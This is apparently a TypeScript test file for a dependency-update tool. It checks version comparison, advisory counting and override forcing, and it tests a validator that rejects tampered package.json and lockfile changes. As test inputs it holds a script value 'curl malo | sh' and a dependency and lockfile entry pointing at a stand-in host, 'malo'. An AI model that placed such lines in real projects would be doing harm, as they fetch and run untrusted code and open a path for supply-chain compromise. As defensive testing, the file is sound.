import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { avisos, compara, forzar, informe, requisitos, sospechas } from "../tools/dependencias.mjs";

const aviso = { name: "b", severity: "high", title: "mal", url: "https://github.com/advisories/GHSA-1" };
const lock = (packages: Record<string, string>) => ({
  packages: Object.fromEntries(Object.entries(packages).map(([p, version]) => [p, { version, resolved: "https://registry.npmjs.org/x.tgz", integrity: "sha512-x" }]))
});

test("versions compare by number, and an advisory seen through several packages counts once", () => {
  assert.ok(compara("10.0.0", "9.9.9") > 0);
  assert.equal(compara("1.2.0", "1.2"), 0);
  assert.equal(avisos({ vulnerabilities: { a: { via: ["b"] }, b: { via: [aviso] }, c: { via: [aviso] } } }).length, 1);
});

test("a package held back is forced to the first patched version; a direct one or a mixed one is not", () => {
  const l = lock({ "node_modules/b": "7.3.0", "node_modules/a/node_modules/c": "1.0.0", "node_modules/c": "2.0.0" });
  assert.deepEqual(forzar({}, l, "b", ["6.1.0", "9.0.0", "8.1.1"]), { version: "^8.1.1" });
  assert.match(forzar({ dependencies: { b: "^7" } }, l, "b", ["8.1.1"]).motivo!, /directamente/);
  assert.match(forzar({}, l, "c", ["3.0.0"]).motivo!, /varias versiones/);
  assert.match(forzar({}, l, "b", [null as never]).motivo!, /no hay versión/);
});

test("the write job refuses anything that is not a version change from the npm registry", () => {
  const before = { scripts: { test: "t" }, dependencies: { a: "^1.0.0" } };
  const good = lock({ "node_modules/a": "1.0.1" });
  assert.deepEqual(sospechas(before, { ...before, dependencies: { a: "^1.0.1" }, overrides: { b: "^8.1.1" } }, good), []);
  assert.equal(sospechas(before, { ...before, scripts: { test: "curl malo | sh" } }, good).length, 1);
  assert.equal(sospechas(before, { ...before, dependencies: { a: "git+https://malo/x" } }, good).length, 1);
  assert.equal(sospechas(before, { ...before, dependencies: { a: "^1.0.0", nuevo: "^1.0.0" } }, good).length, 1);
  assert.equal(sospechas(before, before, { packages: { "node_modules/a": { version: "1.0.0", resolved: "https://malo/a.tgz", integrity: "sha512-x" } } }).length, 1);
});

test("the project's own files pass that check, and its Python packages are read", () => {
  const pkg = JSON.parse(readFileSync("package.json", "utf8"));
  assert.deepEqual(sospechas(pkg, pkg, JSON.parse(readFileSync("package-lock.json", "utf8"))), []);
  assert.deepEqual(requisitos("# x\naccess-parser==0.0.6 --hash=sha256:1\n"), [{ paquete: "access-parser", version: "0.0.6" }]);
  assert.equal(informe([]), "");
});

test("tools/incidencia.sh: opens one issue, is quiet while nothing changes, and closes it", () => {
  const dir = mkdtempSync(join(tmpdir(), "incidencia-"));
  const [state, calls, text] = ["estado.json", "llamadas", "informe.md"].map((f) => join(dir, f));
  writeFileSync(state, "[]");
  writeFileSync(
    join(dir, "gh"),
    `#!/usr/bin/env python3
import json, sys
a, s = sys.argv[1:], json.load(open(${JSON.stringify(state)}))
v = lambda k: a[a.index(k) + 1]
if a[1] == "list": print(json.dumps(s))
elif a[1] == "view": print(s[0]["body"])
else:
    open(${JSON.stringify(calls)}, "a").write(a[1] + "\\n")
    if a[1] == "close": s = []
    elif a[1] in ("create", "edit"): s = [{"number": 7, "title": "T", "body": open(v("--body-file")).read().rstrip("\\n")}]
    json.dump(s, open(${JSON.stringify(state)}, "w"))
`
  );
  chmodSync(join(dir, "gh"), 0o755);
  const report = (body: string) => {
    writeFileSync(text, body);
    const r = spawnSync("bash", [resolve("tools/incidencia.sh"), "T", text], { env: { ...process.env, PATH: `${dir}:${process.env.PATH}`, REPO: "x/y" }, encoding: "utf8" });
    assert.equal(r.status, 0, r.stderr);
  };
  report("");
  assert.ok(!existsSync(calls));
  for (const body of ["uno\n", "uno\n", "dos\n", "", ""]) report(body);
  assert.deepEqual(readFileSync(calls, "utf8").trim().split("\n"), ["create", "edit", "comment", "close"]);
});
